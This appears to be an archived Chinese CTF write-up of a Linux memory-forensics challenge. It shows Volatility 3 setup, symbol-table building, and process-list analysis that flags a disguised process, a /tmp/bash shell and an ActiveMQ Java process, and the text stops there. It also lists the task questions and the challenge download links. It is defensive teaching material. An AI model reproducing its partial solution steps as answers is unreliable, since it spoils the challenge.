---
title: 青少年CTF
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/01/19/qing-shao-nian-ctf
published_at: '2026-01-19'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 青少年CTF 任务名称：攻击者使用什么漏洞入侵了服务器 任务分数：150.00 …
license: 版权归原作者所有
content_hash: sha256:de44ac3cfa90b38346f8f09f9c53af30d2370c8d24b8cf83e9e08383d0121464
---

> **原文标题**：青少年CTF
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/01/19/qing-shao-nian-ctf>
> **发布日期**：2026-01-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年1月19日2026年1月19日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# 青少年CTF

1. 任务名称：攻击者使用什么漏洞入侵了服务器 任务分数：150.00 任务类型：静态Flag 注意：flag格式flag{CVE-2025-12345}
2. 任务2 已完成 任务名称：攻击者的服务器IP 任务分数：150.00 任务类型：静态Flag 注意：flag格式flag{123.123.123.123}
3. 任务3 任务名称：攻击者执行的载荷命令 任务分数：150.00 任务类型：静态Flag flag不包含空格，以flag{}包裹
4. 任务4 任务名称：攻击者进行权限维持可疑的服务路径 任务分数：150.00 任务类型：静态Flag flag格式flag{/tmp/123}
5. 任务5 任务名称：攻击者创建了拥有root权限的账户 任务分数：150.00 任务类型：静态Flag flag格式flag{ubuntu}

---

这题你也看看，我觉得学misc是要会的

6. Traffic Analysis 195人已解答 crayonx yumo jjkk 在这个流量中，寻找重要的信息。
7. 问题1：CVE编号是多少 例：CVE-xxxx-xxxxx
8. 问题2：伪造用户名 例：root
9. 问题3：恶意文件名是什么 例：xxxx.xxx
10. 问题4：运行路径在哪 例：/xxx
11. 问题5：flag的值 例：flag{xxxxx}
12. 问题6：JWT的key是多少 例：xxxxx 提交最终flag的格式如下： flag{md5(问题1*问题2*问题3*问题4*问题5_问题6)}

备份下载1：https://pan.baidu.com/s/14QtnAOAa3fNEKt7YQZRk2A 提取码: dcm2 备份下载2：https://wwboa.lanzouq.com/ivXYo3egom5a 备份下载3：https://pan.quark.cn/s/202c2e1cfe39 提取码：PSgS

[百度网盘 请输入提取码](https://pan.baidu.com/s/14QtnAOAa3fNEKt7YQZRk2A)

百度网盘为您提供文件的网络备份、同步和分享服务。空间大、速度快、安全稳固，支持教育网加速，支持手机端。注册使用百度网盘即可享受免费存储空间

[Traffic Analysis.zip – 蓝奏云](https://wwboa.lanzouq.com/ivXYo3egom5a)

文件大小：40.9 K

[夸克网盘分享](https://pan.quark.cn/s/202c2e1cfe39)

夸克网盘是夸克推出的一款云服务产品，功能包括云存储、高清看剧、文件在线解压、PDF一键转换等。通过夸克网盘可随时随地管理和使用照片、文档、手机资料，目前支持Android、iOS、PC、iPad。

附件链接: https://pan.baidu.com/s/18r_2tksxpCCJNPOfYtIrqw 提取码: 3vc9

[百度网盘 请输入提取码](https://pan.baidu.com/s/18r_2tksxpCCJNPOfYtIrqw)

解压密码4GVcdmtaYMD2UmZmjwQfG8n4

## 取证题

### 第一步：安装基础依赖

首先打开终端，更新系统并安装 git 和 python3 的相关工具：

```bash
sudo apt update
sudo apt install git python3 python3-pip python3-venv -y
```

### 第二步：下载 Volatility 3 源码

将 Volatility 3 克隆到你的本地目录（通常建议放在 /opt 或者你的用户主目录下）：

```bash
git clone https://github.com/volatilityfoundation/volatility3.git
cd volatility3
```

### 第三步：安装 Python 依赖库

**注意：** Kali Linux（以及较新的 Debian/Ubuntu）现在实施了 PEP 668 标准，可能会阻止你直接运行 pip install

创建一个独立的 Python 环境，互不干扰：

```bash
# 1. 创建虚拟环境
python3 -m venv v3env

# 2. 激活虚拟环境 (每次使用 volatility 之前都需要运行这一行)
source v3env/bin/activate

# 3. 安装依赖
pip install -r requirements.txt
```

### 第四步：验证安装

在 volatility3 目录下，尝试运行帮助命令：

```bash
python3 vol.py -h
```

```help
options:
  -h, --help            Show this help message and exit, for specific plugin options use 'vol.py
                        <pluginname> --help'
  -c, --config CONFIG   Load the configuration from a json file
  --parallelism [{processes,threads,off}]
                        Enables parallelism (defaults to off if no argument given)
  -e, --extend EXTEND   Extend the configuration with a new (or changed) setting
  -p, --plugin-dirs PLUGIN_DIRS
                        Semi-colon separated list of paths to find plugins
  -s, --symbol-dirs SYMBOL_DIRS
                        Semi-colon separated list of paths to find symbols
  -v, --verbosity       Increase output verbosity
  -l, --log LOG         Log output to a file as well as the console
  -o, --output-dir OUTPUT_DIR
                        Directory in which to output any generated files
  -q, --quiet           Remove progress feedback
  -r, --renderer RENDERER
                        Determines how to render the output (quick, none, csv, pretty, json, jsonl)
  -f, --file FILE       Shorthand for --single-location=file:// if single-location is not defined
  --write-config        Write configuration JSON file out to config.json
  --save-config SAVE_CONFIG
                        Save configuration JSON file to a file
  --clear-cache         Clears out all short-term cached items
  --cache-path CACHE_PATH
                        Change the default path (/root/.cache/volatility3) used to store the cache
  --offline             Do not search online for additional JSON files
  -u, --remote-isf-url URL
                        Search online for ISF json files
  --filters FILTERS     List of filters to apply to the output (in the form of [+-]columname,pattern[!])
  --hide-columns [HIDE_COLUMNS ...]
                        Case-insensitive space separated list of prefixes to determine which columns to
                        hide in the output if provided
  --single-location SINGLE_LOCATION
                        Specifies a base location on which to stack
  --stackers [STACKERS ...]
                        List of stackers
  --single-swap-locations [SINGLE_SWAP_LOCATIONS ...]
                        Specifies a list of swap layer URIs for use with single-location
选项：
-h, --help            显示此帮助消息并退出，有关特定插件的选项，请使用“vol.py
<pluginname> --help”
-c, --config CONFIG   从 JSON 文件加载配置
--parallelism [{processes,threads,off}]
启用并行处理（如果未提供参数，则默认为 off）
-e, --extend EXTEND   使用新的（或已更改的）设置扩展配置
-p, --plugin-dirs PLUGIN_DIRS
以分号分隔的插件路径列表
-s, --symbol-dirs SYMBOL_DIRS
以分号分隔的符号路径列表
-v, --verbosity       提高输出详细程度
-l, --log LOG         将输出记录到文件和控制台
-o, --output-dir OUTPUT_DIR
输出任何生成文件的目录
-q, --quiet           移除进度反馈
-r, --renderer RENDERER
确定如何渲染输出（quick、none、csv、pretty、json、jsonl）
-f, --file FILE       如果未定义 single-location，则为 --single-location=file:// 的简写
--write-config        将配置​​ JSON 文件写入 config.json
--save-config SAVE_CONFIG
将配置​​ JSON 文件保存到文件
--clear-cache         清除所有短期缓存项
--cache-path CACHE_PATH
更改用于存储缓存的默认路径（/root/.cache/volatility3）
--offline             不在线搜索其他 JSON 文件
-u, --remote-isf-url URL
在线搜索 ISF json 文件
--filters FILTERS     要应用于输出的过滤器列表（格式为 [+-]列名,模式[!])
--hide-columns [HIDE_COLUMNS ...]
不区分大小写的空格分隔前缀列表，用于确定在输出中隐藏哪些列（如果提供）
--single-location SINGLE_LOCATION
指定要堆叠的基础位置
--stackers [STACKERS ...]
堆叠器列表
--single-swap-locations [SINGLE_SWAP_LOCATIONS ...]
指定用于 single-location 的交换层 URI 列表
```

**1任务名称：攻击者使用什么漏洞入侵了服务器 任务分数：150.00 任务类型：静态Flag 注意：flag格式flag{CVE-2025-12345} **

olatility 3 的使用逻辑其实非常像**“动词 + 名词”**的组合。你刚才报错是因为你只给了它“名词”（内存文件），但没给它“动词”（你想干什么）。

它的基本语法结构是这样的：

```bash
python3 vol.py  -f  [内存镜像文件]  [操作系统].[插件名]
```

- -f [文件]：指定你要分析的内存镜像（比如你的 ubtun.lime）。
- [操作系统]：告诉它是 windows、linux 还是 mac。
- [插件名]：告诉它你想查看的具体信息（比如进程、历史命令、文件等）

下面是这个工具的使用的参数指令：

```bash
PLUGIN: invalid choice linux.banners (choose from banners.Banners, configwriter.ConfigWriter, frameworkinfo.FrameworkInfo, isfinfo.IsfInfo, layerwriter.LayerWriter, linux.bash.Bash, linux.boottime.Boottime, linux.capabilities.Capabilities, linux.check_afinfo.Check_afinfo, linux.check_creds.Check_creds, linux.check_idt.Check_idt, linux.check_modules.Check_modules, linux.check_syscall.Check_syscall, linux.ebpf.EBPF, linux.elfs.Elfs, linux.envars.Envars, linux.graphics.fbdev.Fbdev, linux.hidden_modules.Hidden_modules, linux.iomem.IOMem, linux.ip.Addr, linux.ip.Link, linux.kallsyms.Kallsyms, linux.keyboard_notifiers.Keyboard_notifiers, linux.kmsg.Kmsg, linux.kthreads.Kthreads, linux.library_list.LibraryList, linux.lsmod.Lsmod, linux.lsof.Lsof, linux.malfind.Malfind, linux.malware.check_afinfo.Check_afinfo, linux.malware.check_creds.Check_creds, linux.malware.check_idt.Check_idt, linux.malware.check_modules.Check_modules, linux.malware.check_syscall.Check_syscall, linux.malware.hidden_modules.Hidden_modules, linux.malware.keyboard_notifiers.Keyboard_notifiers, linux.malware.malfind.Malfind, linux.malware.modxview.Modxview, linux.malware.netfilter.Netfilter, linux.malware.tty_check.Tty_Check, linux.module_extract.ModuleExtract, linux.modxview.Modxview, linux.mountinfo.MountInfo, linux.netfilter.Netfilter, linux.pagecache.Files, linux.pagecache.InodePages, linux.pagecache.RecoverFs, linux.pidhashtable.PIDHashTable, linux.proc.Maps, linux.psaux.PsAux, linux.pscallstack.PsCallStack, linux.pslist.PsList, linux.psscan.PsScan, linux.pstree.PsTree, linux.ptrace.Ptrace, linux.sockstat.Sockstat, linux.tracing.ftrace.CheckFtrace, linux.tracing.perf_events.PerfEvents, linux.tracing.tracepoints.CheckTracepoints, linux.tty_check.tty_check, linux.vmaregexscan.VmaRegExScan, linux.vmayarascan.VmaYaraScan, linux.vmcoreinfo.VMCoreInfo, mac.bash.Bash, mac.check_syscall.Check_syscall, mac.check_sysctl.Check_sysctl, mac.check_trap_table.Check_trap_table, mac.dmesg.Dmesg, mac.ifconfig.Ifconfig, mac.kauth_listeners.Kauth_listeners, mac.kauth_scopes.Kauth_scopes, mac.kevents.Kevents, mac.list_files.List_Files, mac.lsmod.Lsmod, mac.lsof.Lsof, mac.malfind.Malfind, mac.mount.Mount, mac.netstat.Netstat, mac.proc_maps.Maps, mac.psaux.Psaux, mac.pslist.PsList, mac.pstree.PsTree, mac.socket_filters.Socket_filters, mac.timers.Timers, mac.trustedbsd.Trustedbsd, mac.vfsevents.VFSevents, regexscan.RegExScan, timeliner.Timeliner, vmscan.Vmscan, windows.amcache.Amcache, windows.bigpools.BigPools, windows.cachedump.Cachedump, windows.callbacks.Callbacks, windows.cmdline.CmdLine, windows.cmdscan.CmdScan, windows.consoles.Consoles, windows.crashinfo.Crashinfo, windows.debugregisters.DebugRegisters, windows.deskscan.DeskScan, windows.desktops.Desktops, windows.devicetree.DeviceTree, windows.direct_system_calls.DirectSystemCalls, windows.dlllist.DllList, windows.driverirp.DriverIrp, windows.drivermodule.DriverModule, windows.driverscan.DriverScan, windows.dumpfiles.DumpFiles, windows.envars.Envars, windows.etwpatch.EtwPatch, windows.filescan.FileScan, windows.getservicesids.GetServiceSIDs, windows.getsids.GetSIDs, windows.handles.Handles, windows.hashdump.Hashdump, windows.hollowprocesses.HollowProcesses, windows.iat.IAT, windows.indirect_system_calls.IndirectSystemCalls, windows.info.Info, windows.joblinks.JobLinks, windows.kpcrs.KPCRs, windows.ldrmodules.LdrModules, windows.lsadump.Lsadump, windows.malfind.Malfind, windows.malware.direct_system_calls.DirectSystemCalls, windows.malware.drivermodule.DriverModule, windows.malware.hollowprocesses.HollowProcesses, windows.malware.indirect_system_calls.IndirectSystemCalls, windows.malware.ldrmodules.LdrModules, windows.malware.malfind.Malfind, windows.malware.processghosting.ProcessGhosting, windows.malware.psxview.PsXView, windows.malware.skeleton_key_check.Skeleton_Key_Check, windows.malware.suspicious_threads.SuspiciousThreads, windows.malware.svcdiff.SvcDiff, windows.malware.unhooked_system_calls.UnhookedSystemCalls, windows.mbrscan.MBRScan, windows.memmap.Memmap, windows.mftscan.ADS, windows.mftscan.MFTScan, windows.mftscan.ResidentData, windows.modscan.ModScan, windows.modules.Modules, windows.mutantscan.MutantScan, windows.netscan.NetScan, windows.netstat.NetStat, windows.orphan_kernel_threads.Threads, windows.pe_symbols.PESymbols, windows.pedump.PEDump, windows.poolscanner.PoolScanner, windows.privileges.Privs, windows.processghosting.ProcessGhosting, windows.pslist.PsList, windows.psscan.PsScan, windows.pstree.PsTree, windows.psxview.PsXView, windows.registry.amcache.Amcache, windows.registry.cachedump.Cachedump, windows.registry.certificates.Certificates, windows.registry.getcellroutine.GetCellRoutine, windows.registry.hashdump.Hashdump, windows.registry.hivelist.HiveList, windows.registry.hivescan.HiveScan, windows.registry.lsadump.Lsadump, windows.registry.printkey.PrintKey, windows.registry.scheduled_tasks.ScheduledTasks, windows.registry.userassist.UserAssist, windows.scheduled_tasks.ScheduledT
```

### 前置准备：制作符号表

查看内核版本，利用banner.Banner:

```bash
0x1aa00120      Linux version 6.8.0-49-generic (buildd@lcy02-amd64-028) (x86_64-linux-gnu-gcc-13 (Ubuntu 13.2.0-23ubuntu4) 13.2.0, GNU ld (GNU Binutils for Ubuntu) 2.42) #49-Ubuntu SMP PREEMPT_DYNAMIC  (Ubuntu 6.8.0-49.49-generic 6.8.12)
```

去http://ddebs.ubuntu.com/pool/main/l/linux/linux-image-unsigned-6.8.0-49-generic-dbgsym_6.8.0-49.49_amd64.ddeb下载linux-image-6.8.0-49-generic-dbgsym_6.8.0-49.49_amd64.ddeb

之后将下载好的文件放在vol目录下，用docker开启一个与题目附件版本号相同的镜像：

```bash
sudo docker run -it --rm -v $PWD:/volatility ubuntu:24.04 /bin/bash
```

cd进入vol目录，安装下载的linux-image-6.8.0-49-generic-dbgsym_6.8.0-49.49_amd64.ddeb：

```bash
dpkg -i linux-image-unsigned-6.8.0-49-generic-dbgsym_6.8.0-49.49_amd64.ddeb
```

然后下载lixun版本的dwarf2json:

[volatilityfoundation/dwarf2json：将ELF/DWARF符号和类型信息转换为vol3的中间JSON](https://github.com/volatilityfoundation/dwarf2json)

复制到vol目录下，输入：

```bahs
chmod +x dwarf2json
```

网页上下载下来的拓展名有点长，我删除了不必要的部分。

```bash
./dwarf2json --help
```

若出现：

```bash
root@fe585cbb85a3:/volatility# ./dwarf2json linux --help
Usage: dwarf2json linux [OPTIONS]

      --elf PATH           ELF file PATH to extract symbol and type information
      --elf-symbols PATH   ELF file PATH to extract only symbol information
      --elf-types PATH     ELF file PATH to extract only type information
      --system-map PATH    System.Map file PATH to extract symbol information
```

说明成功，接下来执行以下命令来完成提取符号表：

```bash
 ./dwarf2json linux --elf /usr/lib/debug/boot/vmlinux-6.8.0-49-generic > linux-image-6.8.0-49-generic.json
```

在虚拟机中出现卡死建议加大分配的内存。

成功之后将json文件复制过去：

```bash
cp linux-image-6.8.0-49-generic.json volatility3/framework/symbols/linux
```

手动也可以。

至此完成前期工作，需要耐心。

### 任务一：查找CVE

查看进程

```bash
┌──(root㉿kali)-[/home/kali/Desktop/volatility3-2.26.2]
└─# python3 vol.py -f ubtun.lime linux.pslist.PsList
Volatility 3 Framework 2.26.2
Progress:  100.00               Stacking attempts finished
OFFSET (V)      PID     TID     PPID    COMM    UID     GID     EUID    EGID    CREATION TIME   File output

0x8de041398000  1       1       0       systemd 0       0       0       0       2025-12-22 15:56:58.099978 UTC  Disabled
0x8de04139a8c0  2       2       0       kthreadd        0       0       0       0       2025-12-22 15:56:58.099978 UTC  Disabled
0x8de04139d180  3       3       2       pool_workqueue_ 0       0       0       0       2025-12-22 15:56:58.100978 UTC  Disabled
0x8de0413a8000  4       4       2       kworker/R-rcu_g 0       0       0       0       2025-12-22 15:56:58.100978 UTC  Disabled
0x8de0413aa8c0  5       5       2       kworker/R-rcu_p 0       0       0       0       2025-12-22 15:56:58.100978 UTC  Disabled
0x8de0413ad180  6       6       2       kworker/R-slub_ 0       0       0       0       2025-12-22 15:56:58.100978 UTC  Disabled
0x8de0413b5180  7       7       2       kworker/R-netns 0       0       0       0       2025-12-22 15:56:58.100978 UTC  Disabled
0x8de0413b28c0  9       9       2       kworker/0:0H    0       0       0       0       2025-12-22 15:56:58.100978 UTC  Disabled
0x8de04183d180  12      12      2       kworker/R-mm_pe 0       0       0       0       2025-12-22 15:56:58.100978 UTC  Disabled
0x8de0418428c0  13      13      2       rcu_tasks_kthre 0       0       0       0       2025-12-22 15:56:58.101978 UTC  Disabled
0x8de041845180  14      14      2       rcu_tasks_rude_ 0       0       0       0       2025-12-22 15:56:58.102978 UTC  Disabled
0x8de041840000  15      15      2       rcu_tasks_trace 0       0       0       0       2025-12-22 15:56:58.103978 UTC  Disabled
0x8de04184a8c0  16      16      2       ksoftirqd/0     0       0       0       0       2025-12-22 15:56:58.108978 UTC  Disabled
0x8de04184d180  17      17      2       rcu_preempt     0       0       0       0       2025-12-22 15:56:58.109978 UTC  Disabled
0x8de041848000  18      18      2       migration/0     0       0       0       0       2025-12-22 15:56:58.109978 UTC  Disabled
0x8de041858000  19      19      2       idle_inject/0   0       0       0       0       2025-12-22 15:56:58.109978 UTC  Disabled
0x8de04185d180  20      20      2       cpuhp/0 0       0       0       0       2025-12-22 15:56:58.109978 UTC  Disabled
0x8de041875180  21      21      2       cpuhp/1 0       0       0       0       2025-12-22 15:56:58.110978 UTC  Disabled
0x8de041870000  22      22      2       idle_inject/1   0       0       0       0       2025-12-22 15:56:58.110978 UTC  Disabled
0x8de0418728c0  23      23      2       migration/1     0       0       0       0       2025-12-22 15:56:58.110978 UTC  Disabled
0x8de04187d180  24      24      2       ksoftirqd/1     0       0       0       0       2025-12-22 15:56:58.110978 UTC  Disabled
0x8de04188d180  27      27      2       kdevtmpfs       0       0       0       0       2025-12-22 15:56:58.113978 UTC  Disabled
0x8de041888000  28      28      2       kworker/R-inet_ 0       0       0       0       2025-12-22 15:56:58.114978 UTC  Disabled
0x8de041a2d180  30      30      2       kauditd 0       0       0       0       2025-12-22 15:56:58.121978 UTC  Disabled
0x8de041a28000  31      31      2       khungtaskd      0       0       0       0       2025-12-22 15:56:58.129978 UTC  Disabled
0x8de041a3d180  32      32      2       oom_reaper      0       0       0       0       2025-12-22 15:56:58.131978 UTC  Disabled
0x8de041a3a8c0  34      34      2       kworker/R-write 0       0       0       0       2025-12-22 15:56:58.131978 UTC  Disabled
0x8de041a48000  35      35      2       kcompactd0      0       0       0       0       2025-12-22 15:56:58.137978 UTC  Disabled
0x8de041a4a8c0  36      36      2       ksmd    0       0       0       0       2025-12-22 15:56:58.141978 UTC  Disabled
0x8de041a55180  38      38      2       khugepaged      0       0       0       0       2025-12-22 15:56:58.141978 UTC  Disabled
0x8de041a50000  39      39      2       kworker/R-kinte 0       0       0       0       2025-12-22 15:56:58.141978 UTC  Disabled
0x8de041a528c0  40      40      2       kworker/R-kbloc 0       0       0       0       2025-12-22 15:56:58.141978 UTC  Disabled
0x8de041e45180  41      41      2       kworker/R-blkcg 0       0       0       0       2025-12-22 15:56:58.141978 UTC  Disabled
0x8de041e40000  42      42      2       irq/9-acpi      0       0       0       0       2025-12-22 15:56:58.149978 UTC  Disabled
0x8de04188a8c0  43      43      2       kworker/R-tpm_d 0       0       0       0       2025-12-22 15:56:58.428978 UTC  Disabled
0x8de041e428c0  44      44      2       kworker/R-ata_s 0       0       0       0       2025-12-22 15:56:58.430978 UTC  Disabled
0x8de041d8d180  45      45      2       kworker/R-md    0       0       0       0       2025-12-22 15:56:58.435978 UTC  Disabled
0x8de041f9a8c0  46      46      2       kworker/R-md_bi 0       0       0       0       2025-12-22 15:56:58.435978 UTC  Disabled
0x8de041d88000  47      47      2       kworker/R-edac- 0       0       0       0       2025-12-22 15:56:58.436978 UTC  Disabled
0x8de041f9d180  48      48      2       kworker/R-devfr 0       0       0       0       2025-12-22 15:56:58.436978 UTC  Disabled
0x8de041d8a8c0  49      49      2       watchdogd       0       0       0       0       2025-12-22 15:56:58.445978 UTC  Disabled
0x8de041f98000  50      50      2       kworker/0:1H    0       0       0       0       2025-12-22 15:56:58.486443 UTC  Disabled
0x8de0421e5180  51      51      2       kswapd0 0       0       0       0       2025-12-22 15:56:58.581918 UTC  Disabled
0x8de0421e0000  52      52      2       ecryptfs-kthrea 0       0       0       0       2025-12-22 15:56:58.584407 UTC  Disabled
0x8de0421e28c0  53      53      2       kworker/R-kthro 0       0       0       0       2025-12-22 15:56:58.601799 UTC  Disabled
0x8de04464a8c0  54      54      2       kworker/R-acpi_ 0       0       0       0       2025-12-22 15:56:58.617297 UTC  Disabled
0x8de04464d180  55      55      2       scsi_eh_0       0       0       0       0       2025-12-22 15:56:58.812946 UTC  Disabled
0x8de044648000  56      56      2       kworker/R-scsi_ 0       0       0       0       2025-12-22 15:56:58.813062 UTC  Disabled
0x8de048cf5180  57      57      2       scsi_eh_1       0       0       0       0       2025-12-22 15:56:58.817828 UTC  Disabled
0x8de048cf0000  58      58      2       kworker/R-scsi_ 0       0       0       0       2025-12-22 15:56:58.817865 UTC  Disabled
0x8de048cf28c0  59      59      2       scsi_eh_2       0       0       0       0       2025-12-22 15:56:58.819503 UTC  Disabled
0x8de048cfa8c0  60      60      2       kworker/R-scsi_ 0       0       0       0       2025-12-22 15:56:58.819552 UTC  Disabled
0x8de048d25180  63      63      2       kworker/R-mld   0       0       0       0       2025-12-22 15:56:58.902021 UTC  Disabled
0x8de048d2a8c0  64      64      2       kworker/R-ipv6_ 0       0       0       0       2025-12-22 15:56:58.902205 UTC  Disabled
0x8de048d35180  71      71      2       kworker/R-kstrp 0       0       0       0       2025-12-22 15:56:58.912245 UTC  Disabled
0x8de048cfd180  74      74      2       kworker/u5:0    0       0       0       0       2025-12-22 15:56:58.983370 UTC  Disabled
0x8de048d328c0  75      75      2       kworker/1:1H    0       0       0       0       2025-12-22 15:56:58.990232 UTC  Disabled
0x8de048ef0000  80      80      2       kworker/R-crypt 0       0       0       0       2025-12-22 15:56:59.003194 UTC  Disabled
0x8de049385180  90      90      2       kworker/R-charg 0       0       0       0       2025-12-22 15:56:59.084884 UTC  Disabled
0x8de04969d180  145     145     2       kworker/R-ttm   0       0       0       0       2025-12-22 15:56:59.414797 UTC  Disabled
0x8de0494a5180  183     183     2       kworker/R-raid5 0       0       0       0       2025-12-22 15:56:59.637273 UTC  Disabled
0x8de0494a8000  223     223     2       jbd2/sda2-8     0       0       0       0       2025-12-22 15:56:59.881161 UTC  Disabled
0x8de0496d0000  224     224     2       kworker/R-ext4- 0       0       0       0       2025-12-22 15:56:59.881311 UTC  Disabled
0x8de049380000  317     317     2       kworker/R-kmpat 0       0       0       0       2025-12-22 15:57:00.643106 UTC  Disabled
0x8de04947d180  318     318     2       kworker/R-kmpat 0       0       0       0       2025-12-22 15:57:00.643162 UTC  Disabled
0x8de049030000  698     698     2       kworker/R-cfg80 0       0       0       0       2025-12-22 15:57:03.281986 UTC  Disabled
0x8de046205180  812     812     1       dbus-daemon     101     102     101     102     2025-12-22 15:59:05.214169 UTC  Disabled
0x8de048cf8000  907     907     1       systemd-logind  0       0       0       0       2025-12-22 15:59:05.507983 UTC  Disabled
0x8de0441cd180  982     982     1       unattended-upgr 0       0       0       0       2025-12-22 15:59:05.897759 UTC  Disabled
0x8de044368000  1020    1020    1       agetty  0       0       0       0       2025-12-22 15:59:06.003807 UTC  Disabled
0x8de042f05180  1027    1027    1       agetty  0       0       0       0       2025-12-22 15:59:06.093511 UTC  Disabled
0x8de043ad28c0  1468    1468    1       systemd 0       0       0       0       2025-12-22 16:00:23.555543 UTC  Disabled
0x8de04436a8c0  1469    1469    1468    (sd-pam)        0       0       0       0       2025-12-22 16:00:23.566164 UTC  Disabled
0x8de043cd5180  1659    1659    2       kworker/R-tls-s 0       0       0       0       2025-12-22 16:00:26.303490 UTC  Disabled
0x8de0496d5180  4325    4325    1       java    0       0       0       0       2025-12-22 16:03:26.222448 UTC  Disabled
0x8de045c9a8c0  5749    5749    2       kworker/u4:1    0       0       0       0       2025-12-22 16:32:42.267454 UTC  Disabled
0x8de097485180  6370    6370    2       kworker/0:1     0       0       0       0       2025-12-22 16:35:20.309316 UTC  Disabled
0x8de098bc5180  8362    8362    2       kworker/1:2H    0       0       0       0       2025-12-22 16:35:54.081056 UTC  Disabled
0x8de042f828c0  8832    8832    2       kworker/1:5     0       0       0       0       2025-12-22 16:36:03.938203 UTC  Disabled
0x8de0abda8000  15085   15085   2       psimon  0       0       0       0       2025-12-22 16:36:51.521939 UTC  Disabled
0x8de046428000  19819   19819   2       kworker/u4:5    0       0       0       0       2025-12-22 16:37:02.622770 UTC  Disabled
0x8de0490328c0  19893   19893   1       upowerd 0       0       0       0       2025-12-22 16:37:03.605984 UTC  Disabled
0x8de0a9b0a8c0  33467   33467   1       polkitd 991     991     991     991     2025-12-22 16:39:05.217768 UTC  Disabled
0x8de0441c8000  33471   33471   1       multipathd      0       0       0       0       2025-12-22 16:39:05.242099 UTC  Disabled
0x8de044eb5180  33476   33476   1       udisksd 0       0       0       0       2025-12-22 16:39:05.267431 UTC  Disabled
0x8de043cd28c0  33478   33478   1       systemd-udevd   0       0       0       0       2025-12-22 16:39:05.276495 UTC  Disabled
0x8de076780000  33498   33498   1       rsyslogd        103     104     103     104     2025-12-22 16:39:05.433116 UTC  Disabled
0x8de048ef5180  33503   33503   2       psimon  0       0       0       0       2025-12-22 16:39:05.542706 UTC  Disabled
0x8de0a9b0d180  33516   33516   1       ModemManager    0       0       0       0       2025-12-22 16:39:05.580606 UTC  Disabled
0x8de045ef0000  33891   33891   1       cron    0       0       0       0       2025-12-22 16:39:11.926586 UTC  Disabled
0x8de0abc45180  33895   33895   1       systemd-journal 0       0       0       0       2025-12-22 16:39:11.956720 UTC  Disabled
0x8de0490b28c0  33904   33904   1       systemd-network 998     998     998     998     2025-12-22 16:39:11.999410 UTC  Disabled
0x8de0490b5180  33905   33905   1       systemd-resolve 992     992     992     992     2025-12-22 16:39:12.007622 UTC  Disabled
0x8de043ad0000  33906   33906   1       systemd-timesyn 997     997     997     997     2025-12-22 16:39:12.011630 UTC  Disabled
0x8de0abc40000  39270   39270   1       4       0       0       0       0       2025-12-22 16:39:41.997156 UTC  Disabled
0x8de044e9a8c0  39994   39994   1       sshd    0       0       0       0       2025-12-22 16:40:00.069133 UTC  Disabled
0x8de045ea8000  40216   40216   1       qemu-ga 0       0       0       0       2025-12-22 16:40:04.974947 UTC  Disabled
0x8de0abd028c0  40759   40759   2       psimon  0       0       0       0       2025-12-22 16:41:13.400488 UTC  Disabled
0x8de0a9b5a8c0  40782   40782   39270   bash    0       0       0       0       2025-12-22 16:42:04.912154 UTC  Disabled
0x8de04187a8c0  40796   40796   2       kworker/u4:0    0       0       0       0       2025-12-22 16:42:26.971194 UTC  Disabled
0x8de098bc28c0  40870   40870   2       kworker/1:1     0       0       0       0       2025-12-22 16:45:19.025217 UTC  Disabled
0x8de0461128c0  40964   40964   2       kworker/0:2     0       0       0       0       2025-12-22 16:50:00.773330 UTC  Disabled
0x8de046115180  40967   40967   2       kworker/u4:2    0       0       0       0       2025-12-22 16:50:23.131166 UTC  Disabled
0x8de044e9d180  41046   41046   2       kworker/u4:3    0       0       0       0       2025-12-22 16:55:41.083244 UTC  Disabled
0x8de043a65180  41051   41051   39994   sshd    0       0       0       0       2025-12-22 16:56:03.120382 UTC  Disabled
0x8de048d2d180  41070   41070   39994   sshd    0       0       0       0       2025-12-22 16:56:04.418422 UTC  Disabled
0x8de045c98000  41110   41110   41051   bash    0       0       0       0       2025-12-22 16:56:05.047606 UTC  Disabled
0x8de04a5928c0  41171   41171   41070   sftp-server     0       0       0       0       2025-12-22 16:56:06.065220 UTC  Disabled
0x8de0abc428c0  41242   41242   41110   sudo    0       0       0       0       2025-12-22 16:57:34.197066 UTC  Disabled
0x8de0494a0000  41243   41243   41242   sudo    0       0       0       0       2025-12-22 16:57:34.212489 UTC  Disabled
0x8de0a9b58000  41244   41244   41243   insmod  0       0       0       0       2025-12-22 16:57:34.213107 UTC  Disabled
```

0x8de0abc40000 39270 39270 1 4 0 0 0 0 2025-12-22 16:39:41.997156

0x8de0496d5180 4325 4325 1 java 0 0 0 0 2025-12-22 16:03:26.222448

这两条进程极为可疑，4的命名明显可疑，java这个是CVE经常出现的，xxx.jva是常常有的。

```bash
──(root㉿kali)-[/home/kali/Desktop/volatility3-2.26.2]
└─# python3 vol.py -f ubtun.lime linux.psaux | grep "39270"
39270   1       4       [kworker/0:2]
40782   39270   bash    /tmp/bash

┌──(root㉿kali)-[/home/kali/Desktop/volatility3-2.26.2]
└─# python3 vol.py -f ubtun.lime linux.psaux | grep "40782"
40782   39270   bash    /tmp/bash

┌──(root㉿kali)-[/home/kali/Desktop/volatility3-2.26.2]
└─# python3 vol.py -f ubtun.lime linux.psaux | grep "4325"
4325    1       java    /usr/bin/java -Xms64M -Xmx1G -Djava.util.logging.config.file=logging.properties -Djava.security.auth.login.config=/opt/activemq//conf/login.config -Dcom.sun.management.jmxremote -Djava.awt.headless=true -Djava.io.tmpdir=/opt/activemq//tmp --add-reads=java.xml=java.logging --add-opens java.base/java.security=ALL-UNNAMED --add-opens java.base/java.net=ALL-UNNAMED --add-opens java.base/java.lang=ALL-UNNAMED --add-opens java.base/java.util=ALL-UNNAMED --add-opens java.naming/javax.naming.spi=ALL-UNNAMED --add-opens java.rmi/sun.rmi.transport.tcp=ALL-UNNAMED --add-opens java.base/java.util.concurrent=ALL-UNNAMED --add-opens java.base/java.util.concurrent.atomic=ALL-UNNAMED --add-exports=java.base/sun.net.www.protocol.http=ALL-UNNAMED --add-exports=java.base/sun.net.www.protocol.https=ALL-UNNAMED --add-exports=java.base/sun.net.www.protocol.jar=ALL-UNNAMED 